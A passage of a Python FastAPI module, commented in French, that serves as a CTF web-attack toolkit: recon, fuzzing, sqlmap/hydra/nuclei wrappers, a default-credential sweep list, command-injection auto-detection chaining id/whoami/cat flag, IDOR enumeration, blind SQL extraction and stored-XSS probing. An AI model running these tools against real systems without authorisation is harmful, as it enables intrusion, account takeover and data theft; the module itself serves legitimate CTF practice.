"""Outils web pour CTF : recon rapide, fuzzing, sqlmap, et pont optionnel
vers Caido (si lancé en local avec son API activée). Prévu pour cibler les
services fournis par le challenge (host/port/URL de l'énoncé) — pas pour
scanner des cibles tierces.
"""
from __future__ import annotations

import base64
import html.parser
import http.server
import re
import secrets
import socketserver
import threading
import time
import urllib.parse
from pathlib import Path

import httpx
from fastapi import APIRouter, HTTPException, Request
from fastapi.responses import Response
from pydantic import BaseModel

from .. import caido_integration
from .. import challenges_core as core
from .. import web_tools
from ..config import WORDLISTS_DIR, find_rockyou
from ..process_utils import run_cmd, tool_available

router = APIRouter(prefix="/api/web", tags=["web"])

COMMON_WORDLISTS = {
    "dir-medium": str(WORDLISTS_DIR / "Discovery" / "Web-Content" / "directory-list-2.3-medium.txt"),
    "dir-small": str(WORDLISTS_DIR / "Discovery" / "Web-Content" / "directory-list-2.3-small.txt"),
    "common": str(WORDLISTS_DIR / "Discovery" / "Web-Content" / "common.txt"),
    "api-endpoints": str(WORDLISTS_DIR / "Discovery" / "Web-Content" / "api" / "api-endpoints.txt"),
    "subdomains": str(WORDLISTS_DIR / "Discovery" / "DNS" / "subdomains-top1million-5000.txt"),
    "passwords-small": str(WORDLISTS_DIR / "Passwords" / "Common-Credentials" / "best110.txt"),
    "passwords-top100": str(WORDLISTS_DIR / "Passwords" / "Common-Credentials" / "2024-197_most_used_passwords.txt"),
}


@router.get("/wordlists")
def wordlists():
    from pathlib import Path
    return {k: v for k, v in COMMON_WORDLISTS.items() if Path(v).exists()} | (
        {"rockyou": find_rockyou()} if find_rockyou() else {}
    )


class UrlBody(BaseModel):
    url: str
    via_caido: bool = False


@router.post("/recon")
def recon(body: UrlBody):
    """curl -I + whatweb/nikto si dispo : stack détectée, en-têtes, cookies."""
    out = {}
    cmd = ["curl", "-sS", "-i", "-m", "15"]
    if body.via_caido:
        cmd += ["--proxy", caido_integration.get_caido_proxy_url(), "-k"]
    cmd.append(body.url)
    out["headers"] = run_cmd(cmd, timeout=20).stdout
    if tool_available("whatweb"):
        out["whatweb"] = run_cmd(["whatweb", "-a", "3", body.url], timeout=30).stdout
    if body.via_caido:
        out["via_caido"] = caido_integration.get_caido_proxy_url()
    found = web_tools.find_flag_hints(out["headers"])
    if found["flags"] or found["hints"]:
        out["verdict"] = (f"Flag trouvé : {found['flags'][0]}" if found["flags"]
                           else "Indice trouvé : " + " / ".join(found["hints"]))
        out["flag_candidates"] = found["flags"]
        out["hints"] = found["hints"]
    return out


class _FormParser(html.parser.HTMLParser):
    """Extrait les <form> et leurs champs d'une page -- stdlib seulement,
    pas besoin de BeautifulSoup pour ce qu'on en fait ici."""

    def __init__(self):
        super().__init__()
        self.forms: list[dict] = []
        self._cur: dict | None = None

    def handle_starttag(self, tag, attrs):
        a = dict(attrs)
        if tag == "form":
            self._cur = {"action": a.get("action") or "", "method": (a.get("method") or "GET").upper(), "inputs": []}
            self.forms.append(self._cur)
        elif tag in ("input", "textarea", "select") and self._cur is not None:
            name = a.get("name")
            if name:
                self._cur["inputs"].append({"name": name, "type": (a.get("type") or "text").lower(), "value": a.get("value") or ""})

    def handle_endtag(self, tag):
        if tag == "form":
            self._cur = None


_SKIP_INPUT_TYPES = {"submit", "button", "hidden", "image", "reset", "file"}

# Repère les liens/boutons qui sentent la génération de document ou la vue
# admin (export PDF, impression, badge, rapport...) : c'est très souvent LÀ
# qu'un champ stocké avec une XSS ressort, sur une page différente de celle
# où on l'a saisi -- un scan qui ne regarde que la page de saisie ne le voit
# jamais et laisse croire à tort qu'il n'y a pas de faille (vérifié en
# pratique sur root-me web-serveur "What Side" : le payload n'apparaît que
# dans le PDF généré après inscription+connexion, jamais sur /signup.php).
_SINK_KEYWORDS = re.compile(
    r"(export|pdf|imprimer|print|ticket|facture|invoice|rapport|report|t[ée]l[ée]charger|"
    r"download|admin|signature|g[ée]n[ée]rer|generate|\bcv\b|badge|profil|profile|compte|account)",
    re.I,
)


def _extract_sink_hints(html_text: str, base_url: str, limit: int = 8) -> list[dict]:
    hints = []
    seen = set()
    for m in re.finditer(r'<a\s[^>]*href=["\']([^"\'#][^"\']*)["\'][^>]*>(.*?)</a>', html_text, re.I | re.S):
        href, inner = m.group(1), m.group(2)
        text = re.sub(r"<[^>]+>", " ", inner)
        text = re.sub(r"\s+", " ", text).strip()
        label = text or href
        if not (_SINK_KEYWORDS.search(label) or _SINK_KEYWORDS.search(href)):
            continue
        full = urllib.parse.urljoin(base_url, href)
        if full in seen:
            continue
        seen.add(full)
        hints.append({"text": label[:80], "url": full})
        if len(hints) >= limit:
            break
    return hints


@router.post("/scan")
async def scan(body: UrlBody):
    """Point d'entrée de l'assistant pas-à-pas : récupère la page et repère
    tout seul les points d'injection plausibles (paramètres de l'URL, champs
    de formulaire) pour éviter d'avoir à construire les gabarits {PAYLOAD} à
    la main. Pas d'IA ici, juste du parsing de page + des règles simples."""
    async with web_tools.make_client(body.via_caido) as client:
        resp, elapsed, err = await web_tools.send_request(client, body.url, "GET")
    if err or resp is None:
        raise HTTPException(400, f"impossible de charger la page: {err}")

    parser = _FormParser()
    try:
        parser.feed(resp.text)
    except Exception:
        pass

    title_m = re.search(r"<title[^>]*>(.*?)</title>", resp.text, re.I | re.S)
    parsed = urllib.parse.urlparse(body.url)
    query_params = list(urllib.parse.parse_qs(parsed.query).keys())

    candidates: list[dict] = []
    for name in query_params:
        url_t = re.sub(rf"([?&]{re.escape(name)}=)[^&]*", r"\1{PAYLOAD}", body.url, count=1)
        candidates.append({
            "id": f"query:{name}", "kind": "paramètre d'URL", "name": name,
            "method": "GET", "url_template": url_t, "data_template": None,
            "description": f"paramètre « {name} » dans l'URL",
        })
    for i, form in enumerate(parser.forms):
        action = urllib.parse.urljoin(body.url, form["action"]) if form["action"] else body.url
        method = form["method"] if form["method"] in ("GET", "POST") else "POST"
        fields = [f for f in form["inputs"] if f["type"] not in _SKIP_INPUT_TYPES]
        for f in fields:
            others = "&".join(f"{o['name']}={o['value']}" for o in form["inputs"] if o is not f)
            if method == "GET":
                sep = "&" if "?" in action else "?"
                url_t = f"{action}{sep}{(others + '&') if others else ''}{f['name']}={{PAYLOAD}}"
                data_t = None
            else:
                url_t = action
                data_t = f"{(others + '&') if others else ''}{f['name']}={{PAYLOAD}}"
            candidates.append({
                "id": f"form{i}:{f['name']}", "kind": f"champ de formulaire ({method})", "name": f["name"],
                "method": method, "url_template": url_t, "data_template": data_t,
                "description": f"champ « {f['name']} » du formulaire #{i + 1} ({method} → {action})",
            })

    sink_hints = _extract_sink_hints(resp.text, body.url)
    found = web_tools.find_flag_hints(resp.text)

    return {
        "status": resp.status_code,
        "title": (title_m.group(1).strip() if title_m else None),
        "server": resp.headers.get("server"),
        "powered_by": resp.headers.get("x-powered-by"),
        "forms_count": len(parser.forms),
        "query_params_count": len(query_params),
        "candidates": candidates,
        "flag_candidates": found["flags"],
        "hints": found["hints"],
        "sink_hints": sink_hints,
        "sink_hints_note": (
            "Liens/boutons qui sentent la génération de document ou une vue admin -- c'est très "
            "souvent LÀ qu'un champ stocké avec une XSS ressort, sur une page différente de celle "
            "où on l'a saisi. Si tu testes une XSS stockée, ajoute ces URLs en echo_urls du "
            "probeur « XSS stockée » ci-dessous."
        ) if sink_hints else None,
    }


class CustomRequestBody(BaseModel):
    url: str
    method: str = "GET"
    data: str | None = None
    cookie: str | None = None
    headers: dict | None = None  # ex: {"X-Forwarded-For": "127.0.0.1", "User-Agent": "admin"}
    via_caido: bool = False
    save_as: str | None = None  # nom de fichier -- sauvegarde la réponse BRUTE (PDF, zip, image...)
    ctf: str | None = None      # dans loot/ du challenge actif, pour l'analyser ensuite
    cat: str | None = None      # avec les outils forensics/rev déjà là (strings, binwalk...)
    chall: str | None = None


@router.post("/request")
async def custom_request(body: CustomRequestBody):
    """Envoie une requête avec des en-têtes personnalisés -- beaucoup de
    challenges web basiques (contournement de restriction IP via
    X-Forwarded-For, vérification de User-Agent, Referer, Authorization
    Basic fait à la main...) ne se jouent QUE sur un en-tête, ce que
    Recon/Analyser la page ne permettent pas de personnaliser."""
    async with web_tools.make_client(body.via_caido) as client:
        resp, elapsed, err = await web_tools.send_request(
            client, body.url, body.method, body.data, body.headers, body.cookie
        )
    if err or resp is None:
        raise HTTPException(400, f"requête échouée : {err}")
    found = web_tools.find_flag_hints(resp.text)
    body_preview = resp.text[:3000]
    if found["flags"]:
        verdict = f"Flag trouvé : {found['flags'][0]}"
    elif found["hints"]:
        verdict = "Indice trouvé dans la page : " + " / ".join(found["hints"])
    else:
        verdict = (f"Pas de flag ni d'indice détecté automatiquement (statut {resp.status_code}) -- "
                   "regarde body_preview/response_headers (texte qui a changé, en-tête inhabituel...).")

    saved_path = None
    if body.save_as and body.ctf and body.cat and body.chall:
        # Beaucoup de challenges renvoient un fichier (PDF généré, zip, image)
        # et pas du HTML -- sans ça, body_preview montre juste du binaire
        # illisible et il n'y a aucun moyen d'ouvrir le résultat dans
        # strings/binwalk/pdftotext (vérifié en pratique : root-me
        # web-serveur "What Side", le générateur d'attestation PDF).
        name = Path(body.save_as).name
        if name:
            try:
                dest_dir = core.challenge_dir(body.ctf, body.cat, body.chall) / "loot"
                dest_dir.mkdir(parents=True, exist_ok=True)
                dest = dest_dir / name
                dest.write_bytes(resp.content)
                saved_path = f"loot/{name}"
                verdict += f" -- réponse sauvegardée dans {saved_path} (analysable depuis Forensics/Reverse)."
            except ValueError:
                pass  # ctf/cat/chall invalide -- on ignore la sauvegarde, pas bloquant

    return {
        "verdict": verdict,
        "saved_path": saved_path,
        "flag_candidates": found["flags"],
        "hints": found["hints"],
        "status": resp.status_code,
        "elapsed": round(elapsed, 3),
        "response_headers": dict(resp.headers),
        "body_preview": body_preview,
    }


class FuzzBody(BaseModel):
    url: str  # doit contenir FUZZ
    wordlist_key: str = "dir-medium"
    extensions: str | None = None  # ex: "php,txt,html"
    tool: str = "ffuf"  # ffuf | gobuster | feroxbuster
    ctf: str | None = None
    cat: str | None = None
    chall: str | None = None
    via_caido: bool = False
    extra_args: list[str] = []


class BypassSweepBody(BaseModel):
    url: str
    cookie: str | None = None
    via_caido: bool = False


@router.post("/bypass-sweep")
async def bypass_sweep_route(body: BypassSweepBody):
    """Essaie d'un coup les en-têtes de contournement les plus courants
    (IP interne via X-Forwarded-For/X-Real-IP/X-Client-IP, User-Agent
    admin/bot/curl) au lieu de les cocher un par un -- repère ceux qui
    changent la réponse par rapport à une requête de référence."""
    return await web_tools.bypass_sweep(body.url, body.cookie, body.via_caido)


_COMMON_CREDS = [
    ("admin", "admin"), ("admin", "password"), ("admin", "admin123"),
    ("admin", "letmein"), ("admin", "123456"), ("admin", "root"),
    ("admin", ""), ("root", "root"), ("root", "toor"),
    ("test", "test"), ("guest", "guest"), ("user", "user"),
]


class WeakAuthSweepBody(BaseModel):
    url: str
    via_caido: bool = False


@router.post("/weak-auth-sweep")
async def weak_auth_sweep(body: WeakAuthSweepBody):
    """Essaie des couples identifiant/mot de passe classiques -- en Basic
    Auth si le site en demande (401 + WWW-Authenticate), sinon sur le
    premier formulaire de connexion trouvé sur la page -- au lieu de les
    taper un par un à la main."""
    async with web_tools.make_client(body.via_caido) as client:
        resp0, _, _ = await web_tools.send_request(client, body.url, "GET", None, None, None)

        if resp0 is not None and resp0.status_code == 401 and "basic" in resp0.headers.get("www-authenticate", "").lower():
            attempts = []
            for user, pw in _COMMON_CREDS:
                hdrs = {"Authorization": "Basic " + base64.b64encode(f"{user}:{pw}".encode()).decode()}
                resp, _, _ = await web_tools.send_request(client, body.url, "GET", None, hdrs, None)
                ok = resp is not None and resp.status_code != 401
                attempts.append({"user": user, "pass": pw, "status": resp.status_code if resp else None, "success": ok})
                if ok:
                    found = web_tools.find_flag_hints(resp.text)
                    extra = f" Flag : {found['flags'][0]}" if found["flags"] else (f" Indice : {found['hints'][0]}" if found["hints"] else "")
                    return {
                        "mode": "basic_auth",
                        "verdict": f"Succès avec {user}:{pw} (statut {resp.status_code}).{extra}",
                        "found_creds": {"user": user, "pass": pw}, "attempts": attempts,
                    }
            return {
                "mode": "basic_auth", "found_creds": None, "attempts": attempts,
                "verdict": "Aucun identifiant courant ne fonctionne en Basic Auth -- essaie Hydra avec un "
                           "dictionnaire complet, ou un identifiant propre au contexte du challenge.",
            }

        forms = await _fetch_forms(client, body.url)
        login_form = next((f for f in forms if any(_PASSWORD_FIELD_RE.search(i["name"]) for i in f["inputs"])), None)
        if login_form is None:
            raise HTTPException(400, "ni Basic Auth (401) ni formulaire avec un champ mot de passe trouvé sur cette page.")

        login_field = next((i["name"] for i in login_form["inputs"]
                             if _LOGINLIKE_FIELD_RE.search(i["name"]) and not _PASSWORD_FIELD_RE.search(i["name"])), None)
        pass_field = next((i["name"] for i in login_form["inputs"] if _PASSWORD_FIELD_RE.search(i["name"])), None)
        if not login_field or not pass_field:
            raise HTTPException(400, f"formulaire trouvé ({login_form['action']}) mais impossible d'identifier "
                                      "le champ login et/ou mot de passe dedans.")

        async def _try(user: str, pw: str):
            data = _build_form_data(login_form, {
                login_field: urllib.parse.quote_plus(user), pass_field: urllib.parse.quote_plus(pw),
            })
            if login_form["method"] == "GET":
                sep = "&" if "?" in login_form["action"] else "?"
                return await web_tools.send_request(client, login_form["action"] + sep + data, "GET", None, None, None)
            return await web_tools.send_request(client, login_form["action"], "POST", data, None, None)

        # référence : un identifiant qui ne peut pas exister, pour détecter
        # un vrai succès par différence plutôt qu'un statut 200 générique
        # (beaucoup de pages de login renvoient 200 même en cas d'échec).
        bad_resp, _, _ = await _try("xXnonexistentXx", "xXnonexistentXx")
        base_len = len(bad_resp.text) if bad_resp else None
        base_status = bad_resp.status_code if bad_resp else None

        attempts = []
        for user, pw in _COMMON_CREDS:
            resp, _, err = await _try(user, pw)
            if resp is None:
                attempts.append({"user": user, "pass": pw, "note": f"erreur réseau: {err}"})
                continue
            differs = resp.status_code != base_status or len(resp.text) != base_len
            attempts.append({"user": user, "pass": pw, "status": resp.status_code, "length": len(resp.text),
                              "differs_from_baseline": differs})
            if differs:
                found = web_tools.find_flag_hints(resp.text)
                extra = f" Flag : {found['flags'][0]}" if found["flags"] else (f" Indice : {found['hints'][0]}" if found["hints"] else "")
                return {
                    "mode": "form_login",
                    "login_form": {"action": login_form["action"], "method": login_form["method"]},
                    "verdict": f"Réponse différente avec {user}:{pw} -- probable succès.{extra}",
                    "found_creds": {"user": user, "pass": pw}, "attempts": attempts,
                }
        return {
            "mode": "form_login",
            "login_form": {"action": login_form["action"], "method": login_form["method"]},
            "found_creds": None, "attempts": attempts,
            "verdict": "Aucun identifiant courant ne donne une réponse différente -- essaie Hydra "
                       "(dictionnaire complet) ou un identifiant propre au contexte du challenge.",
        }


class CmdiAutoDetectBody(BaseModel):
    url_template: str  # doit contenir {PAYLOAD}
    method: str = "GET"
    data_template: str | None = None
    cookie: str | None = None
    headers: dict | None = None
    base_value: str = ""
    via_caido: bool = False


@router.post("/cmdi/auto-detect")
async def cmdi_auto_detect_route(body: CmdiAutoDetectBody):
    """Injection de commande à sortie reflétée : essaie chaque séparateur
    courant (; | || && backticks $()) avec un marqueur unique, et si trouvé,
    enchaîne direct quelques commandes de reconnaissance (id, whoami, cat
    flag...) -- pas besoin de deviner le séparateur ni de relancer une
    requête par commande à la main."""
    return await web_tools.cmdi_auto_detect(
        url_template=body.url_template, method=body.method, data_template=body.data_template,
        headers=body.headers, cookie=body.cookie, base_value=body.base_value, via_caido=body.via_caido,
    )


class IdorSweepBody(BaseModel):
    url_template: str  # doit contenir {ID}
    ids: list[str] | None = None
    id_range: list[int] | None = None  # [debut, fin] inclus, alternative à `ids`
    cookie: str | None = None
    via_caido: bool = False


@router.post("/idor-sweep")
async def idor_sweep_route(body: IdorSweepBody):
    """IDOR / énumération d'ID : essaie chaque ID d'une liste ou d'une plage
    à la place de {ID} dans l'URL (accès à la ressource d'un autre
    utilisateur sans y être autorisé), et repère ceux dont la réponse
    diffère vraiment du premier essai."""
    ids: list[str] = list(body.ids or [])
    if body.id_range:
        lo, hi = body.id_range[0], body.id_range[1]
        if hi - lo > 500:
            raise HTTPException(400, "plage trop large (max 500 ID d'un coup) -- réduis id_range.")
        ids += [str(i) for i in range(lo, hi + 1)]
    if not ids:
        raise HTTPException(400, "donne `ids` (liste) ou `id_range` ([début, fin]).")
    return await web_tools.idor_sweep(body.url_template, ids, body.cookie, body.via_caido)


@router.post("/fuzz")
def fuzz(body: FuzzBody):
    wl = COMMON_WORDLISTS.get(body.wordlist_key, body.wordlist_key)
    scans_out = None
    if body.ctf and body.cat and body.chall:
        d = core.challenge_dir(body.ctf, body.cat, body.chall) / "scans"
        d.mkdir(parents=True, exist_ok=True)
        scans_out = d / f"{body.tool}_fuzz.json"
    proxy = caido_integration.get_caido_proxy_url() if body.via_caido else None

    if body.tool == "ffuf":
        cmd = ["ffuf", "-u", body.url, "-w", wl, "-mc", "200,204,301,302,307,401,403"]
        if body.extensions:
            cmd += ["-e", "," + body.extensions.replace(",", ",.")]
        if scans_out:
            cmd += ["-o", str(scans_out), "-of", "json"]
        if proxy:
            cmd += ["-x", proxy, "-k"]
    elif body.tool == "gobuster":
        base_url = body.url.split("FUZZ")[0]
        cmd = ["gobuster", "dir", "-u", base_url, "-w", wl, "-q"]
        if body.extensions:
            cmd += ["-x", body.extensions]
        if proxy:
            cmd += ["--proxy", proxy, "-k"]
    elif body.tool == "feroxbuster":
        base_url = body.url.split("FUZZ")[0]
        cmd = ["feroxbuster", "-u", base_url, "-w", wl, "--silent"]
        if body.extensions:
            cmd += ["-x", body.extensions]
        if proxy:
            cmd += ["--proxy", proxy, "-k", "--insecure"]
    else:
        raise HTTPException(400, "tool doit être ffuf, gobuster ou feroxbuster")
    cmd += body.extra_args
    r = run_cmd(cmd, timeout=180)
    return {"ok": r.ok, "stdout": r.stdout, "stderr": r.stderr, "scans_file": str(scans_out) if scans_out else None,
            "via_caido": proxy}


class SqlmapBody(BaseModel):
    url: str
    data: str | None = None  # corps POST éventuel
    cookie: str | None = None
    extra_args: list[str] = []
    dump: bool = False
    via_caido: bool = False


@router.post("/sqlmap")
def sqlmap(body: SqlmapBody):
    if not tool_available("sqlmap"):
        raise HTTPException(409, "sqlmap non installé")
    cmd = ["sqlmap", "-u", body.url, "--batch"]
    if body.data:
        cmd += ["--data", body.data]
    if body.cookie:
        cmd += ["--cookie", body.cookie]
    if body.dump:
        cmd += ["--dump"]
    if body.via_caido:
        cmd += [f"--proxy={caido_integration.get_caido_proxy_url()}"]
    cmd += body.extra_args
    r = run_cmd(cmd, timeout=300)
    return {"ok": r.ok, "stdout": r.stdout, "stderr": r.stderr,
            "error": r.error, "tool_missing": r.tool_missing}


class NucleiBody(BaseModel):
    url: str
    via_caido: bool = False
    extra_args: list[str] = []


@router.post("/nuclei")
def nuclei(body: NucleiBody):
    if not tool_available("nuclei"):
        raise HTTPException(409, "nuclei non installé")
    cmd = ["nuclei", "-u", body.url, "-silent"]
    if body.via_caido:
        cmd += ["-proxy", caido_integration.get_caido_proxy_url()]
    cmd += body.extra_args
    r = run_cmd(cmd, timeout=180)
    return {"ok": r.ok, "stdout": r.stdout}


class HydraBody(BaseModel):
    target: str          # host ou url
    service: str         # ssh, ftp, http-post-form, etc.
    user: str | None = None
    userlist: str | None = None
    password_wordlist_key: str = "rockyou"
    extra_args: list[str] = []


@router.post("/hydra")
def hydra(body: HydraBody):
    if not tool_available("hydra"):
        raise HTTPException(409, "hydra non installé")
    pw = find_rockyou() if body.password_wordlist_key == "rockyou" else COMMON_WORDLISTS.get(body.password_wordlist_key)
    if not pw:
        raise HTTPException(409, "wordlist de mots de passe introuvable")
    cmd = ["hydra"]
    if body.user:
        cmd += ["-l", body.user]
    elif body.userlist:
        cmd += ["-L", body.userlist]
    cmd += ["-P", pw]
    # syntaxe moderne "module://host[:port]/chemin" (ex: http-get://host/path) :
    # target porte déjà le module, un `service` séparé serait redondant/faux
    # et ferait planter l'appel (hydra le prendrait pour un 2e target).
    if "://" in body.target:
        cmd += [body.target]
    else:
        cmd += [body.target, body.service]
    cmd += body.extra_args
    r = run_cmd(cmd, timeout=300)
    return {"ok": r.ok, "stdout": r.stdout, "stderr": r.stderr,
            "error": r.error, "tool_missing": r.tool_missing}


# ── Injection SQL aveugle (boolean-based / time-based) ──────────────────
class SqliCalibrateBody(BaseModel):
    url_template: str  # doit contenir {PAYLOAD}
    method: str = "GET"
    data_template: str | None = None
    cookie: str | None = None
    headers: dict | None = None
    true_payload: str
    false_payload: str
    via_caido: bool = False


@router.post("/sqli/calibrate")
async def sqli_calibrate(body: SqliCalibrateBody):
    """Envoie un payload censé être VRAI et un censé être FAUX, puis propose
    un oracle (longueur, statut ou marqueur texte) à réutiliser pour
    l'extraction. Étape manuelle classique avant toute extraction blind."""
    url_t = body.url_template.replace("{PAYLOAD}", body.true_payload)
    url_f = body.url_template.replace("{PAYLOAD}", body.false_payload)
    data_t = body.data_template.replace("{PAYLOAD}", body.true_payload) if body.data_template else None
    data_f = body.data_template.replace("{PAYLOAD}", body.false_payload) if body.data_template else None
    async with web_tools.make_client(body.via_caido) as client:
        resp_t, elapsed_t, err_t = await web_tools.send_request(client, url_t, body.method, data_t, body.headers, body.cookie, payload=body.true_payload)
        resp_f, elapsed_f, err_f = await web_tools.send_request(client, url_f, body.method, data_f, body.headers, body.cookie, payload=body.false_payload)
    if err_t or err_f:
        raise HTTPException(400, f"erreur requête: {err_t or err_f}")
    len_t, len_f = len(resp_t.text), len(resp_f.text)
    # mots présents dans l'une mais pas l'autre -> candidats de marqueur
    words_t, words_f = set(resp_t.text.split()), set(resp_f.text.split())
    only_in_true = [w for w in (words_t - words_f) if 3 <= len(w) <= 40][:10]
    only_in_false = [w for w in (words_f - words_t) if 3 <= len(w) <= 40][:10]
    suggestion = "length_diff"
    if only_in_true:
        suggestion = "marker_present"
    elif resp_t.status_code != resp_f.status_code:
        suggestion = "status_diff"
    return {
        "true_response": {"status": resp_t.status_code, "length": len_t, "time": elapsed_t},
        "false_response": {"status": resp_f.status_code, "length": len_f, "time": elapsed_f},
        "marker_candidates_true_only": only_in_true,
        "marker_candidates_false_only": only_in_false,
        "suggested_oracle_mode": suggestion,
    }


class SqliAutoDetectBody(BaseModel):
    url_template: str  # doit contenir {PAYLOAD}
    method: str = "GET"
    data_template: str | None = None
    cookie: str | None = None
    headers: dict | None = None
    base_value: str = "1"
    via_caido: bool = False
    auto_extract: bool = True  # enchaîne direct l'extraction si un wrapper est trouvé
    engine: str = "mysql"
    query: str = "database()"


@router.post("/sqli/auto-detect")
async def sqli_auto_detect_route(body: SqliAutoDetectBody):
    """Remplace calibrate + choix manuel du wrapper : essaie une signature
    d'erreur SQL, puis sweep tous les wrappers booléens connus (int, string
    simple/double quote, avec/sans commentaire, AND/OR) automatiquement.
    Si un wrapper marche, enchaîne direct l'extraction de `query` --
    l'utilisateur n'a plus qu'à donner l'URL/template et regarder le résultat."""
    result = await web_tools.sqli_auto_detect(
        url_template=body.url_template, method=body.method, data_template=body.data_template,
        headers=body.headers, cookie=body.cookie, base_value=body.base_value, via_caido=body.via_caido,
    )
    if body.auto_extract and result.get("wrapper") and result.get("oracle_mode"):
        oracle = web_tools.Oracle(
            mode=result["oracle_mode"], true_marker=result.get("true_marker"),
            true_len=result.get("true_len"), false_len=result.get("false_len"),
            true_status=result.get("true_status"),
        )
        progress = await web_tools.blind_extract(
            url_template=body.url_template, method=body.method, data_template=body.data_template,
            headers=body.headers, cookie=body.cookie, oracle=oracle, engine=body.engine,
            wrapper=result["wrapper"], base_value=body.base_value, query=body.query,
            max_length=48, time_based_delay=1.5, time_based=False,
            request_timeout=10.0, time_budget_seconds=60.0, via_caido=body.via_caido,
        )
        result["extraction"] = progress.__dict__
    return result


class SqliExtractBody(BaseModel):
    url_template: str
    method: str = "GET"
    data_template: str | None = None
    cookie: str | None = None
    headers: dict | None = None
    engine: str = "mysql"
    wrapper: str = "int"
    base_value: str = "1"
    query: str = "database()"
    max_length: int = 64
    time_based: bool = False
    time_based_delay: float = 2.0
    request_timeout: float = 10.0
    time_budget_seconds: float = 90.0
    oracle_mode: str = "length_diff"
    true_marker: str | None = None
    true_len: int | None = None
    false_len: int | None = None
    true_status: int | None = None
    time_threshold: float = 3.0
    via_caido: bool = False


@router.post("/sqli/blind-extract")
async def sqli_blind_extract(body: SqliExtractBody):
    """Extraction automatique par dichotomie (longueur puis caractère par
    caractère, recherche binaire sur le code ASCII) — boolean-based ou
    time-based selon `time_based`. Budget de temps borné pour ne jamais
    bloquer indéfiniment ; renvoie le résultat partiel sinon."""
    oracle = web_tools.Oracle(
        mode=body.oracle_mode, true_marker=body.true_marker, true_len=body.true_len,
        false_len=body.false_len, true_status=body.true_status, time_threshold=body.time_threshold,
    )
    progress = await web_tools.blind_extract(
        url_template=body.url_template, method=body.method, data_template=body.data_template,
        headers=body.headers, cookie=body.cookie, oracle=oracle, engine=body.engine,
        wrapper=body.wrapper, base_value=body.base_value, query=body.query,
        max_length=body.max_length, time_based_delay=body.time_based_delay,
        time_based=body.time_based, request_timeout=body.request_timeout,
        time_budget_seconds=body.time_budget_seconds, via_caido=body.via_caido,
    )
    return progress.__dict__


@router.get("/sqli/engines")
def sqli_engines():
    return {
        "engines": list(web_tools.SQL_ENGINES.keys()),
        "wrappers": list(web_tools.BOOLEAN_WRAPPERS.keys()),
    }


# ── Autres injections : XSS / SSTI / LFI / commande / NoSQLi ───────────
class ProbeBody(BaseModel):
    url_template: str  # {PAYLOAD}
    method: str = "GET"
    data_template: str | None = None
    cookie: str | None = None
    headers: dict | None = None
    via_caido: bool = False


@router.post("/xss/test")
async def xss_test(body: ProbeBody):
    """Détecte uniquement la XSS RÉFLÉCHIE (le payload doit réapparaître dans
    LA MÊME réponse). Si ce test ne trouve rien, ça ne veut pas dire qu'il n'y
    a pas d'XSS : beaucoup de challenges stockent la valeur et ne l'affichent
    que sur une AUTRE page (profil, export PDF, panel admin...) -- pour ce
    cas, utilise /xss/probe-stored ci-dessous, pas ce testeur."""
    results = []
    async with web_tools.make_client(body.via_caido) as client:
        for payload in web_tools.XSS_PAYLOADS:
            url = body.url_template.replace("{PAYLOAD}", payload)
            data = body.data_template.replace("{PAYLOAD}", payload) if body.data_template else None
            resp, elapsed, err = await web_tools.send_request(client, url, body.method, data, body.headers, body.cookie, payload=payload)
            reflected_raw = bool(resp and web_tools.is_xss_hit(payload, resp.text))
            results.append({"payload": payload, "reflected_unescaped": reflected_raw, "error": err})
    return {"results": results}


# Pages "courantes" où un champ stocké ressort souvent, en plus des liens
# trouvés sur la page et de ceux indiqués explicitement (echo_urls).
_SINK_GUESS_PATHS = [
    "/profile", "/profil", "/account", "/compte", "/me", "/user", "/users",
    "/admin", "/dashboard", "/list", "/liste", "/view", "/export", "/pdf",
    "/print", "/imprimer", "/report", "/rapport", "/ticket", "/comments",
    "/commentaires", "/messages", "/history", "/historique", "/notes", "/cv",
    "/invoice", "/facture",
]
_STATIC_EXT = (".css", ".js", ".png", ".jpg", ".jpeg", ".gif", ".svg", ".ico",
               ".woff", ".woff2", ".ttf", ".map")
_AVOID_LINK_KEYWORDS = ("logout", "deconnexion", "déconnexion", "signout", "delete", "supprimer")


def _same_origin_links(html_text: str, base_url: str, limit: int = 12) -> list[str]:
    origin = urllib.parse.urlparse(base_url)
    found: list[str] = []
    seen: set[str] = set()
    for m in re.finditer(r'href=["\']([^"\'#]+)', html_text, re.I):
        href = m.group(1)
        if href.startswith(("mailto:", "javascript:", "tel:")):
            continue
        full = urllib.parse.urljoin(base_url, href)
        p = urllib.parse.urlparse(full)
        if p.netloc != origin.netloc:
            continue
        low = full.lower()
        if low.endswith(_STATIC_EXT) or any(k in low for k in _AVOID_LINK_KEYWORDS) or full in seen:
            continue
        seen.add(full)
        found.append(full)
        if len(found) >= limit:
            break
    return found


class StoredXssProbeBody(BaseModel):
    url_template: str  # {PAYLOAD}
    method: str = "GET"
    data_template: str | None = None
    cookie: str | None = None
    headers: dict | None = None
    source_page: str | None = None  # page où le champ a été repéré (pour en suivre les liens) ; sinon devine depuis url_template
    echo_urls: list[str] = []  # pages à revisiter en plus (ex: panel admin, export...)
    via_caido: bool = False


async def _crawl_and_check(
    client: httpx.AsyncClient, *, submit_url: str, submit_method: str, submit_data: str | None,
    headers: dict | None, cookie: str | None, source_page: str | None, echo_urls: list[str], check_fn,
    submit_payload: str | None = None,
) -> tuple[list[dict], httpx.Response | None, str | None]:
    """Moteur commun à toute recherche de faille STOCKÉE (XSS, SSTI...) : un
    payload soumis à un endroit peut ne se manifester que sur une page
    DIFFÉRENTE (profil, panel admin, export...), jamais dans la réponse
    immédiate -- un testeur qui ne regarde que celle-ci répond toujours "rien
    trouvé" à tort sur ce cas pourtant très courant en CTF (vérifié : root-me
    web-serveur "What Side" ne montre son payload QUE dans le PDF généré
    après inscription+connexion, jamais sur la page de saisie). Soumet une
    fois, puis revisite -- avec la MÊME session (cookies conservés) -- les
    pages indiquées (echo_urls), les liens same-origin de source_page, et une
    liste de pages "courantes" devinées (profil, admin, export...) ; chaque
    page est passée à check_fn(text) -> dict (au moins {"found": bool})."""
    checked: list[dict] = []
    seen_urls: set[str] = set()

    def _add(label: str, resp: httpx.Response | None, url_shown: str):
        seen_urls.add(url_shown)
        if resp is None:
            checked.append({"url": url_shown, "label": label, "status": None, "found": False})
            return
        checked.append({"url": url_shown, "label": label, "status": resp.status_code, **check_fn(resp.text)})

    resp0, _, err0 = await web_tools.send_request(client, submit_url, submit_method, submit_data, headers, cookie, payload=submit_payload)
    _add("soumission (réponse immédiate)", resp0, submit_url[:200])
    if resp0 is None:
        return checked, None, err0

    # PAS de "re-chargement de la même URL sans le payload" ici : quand
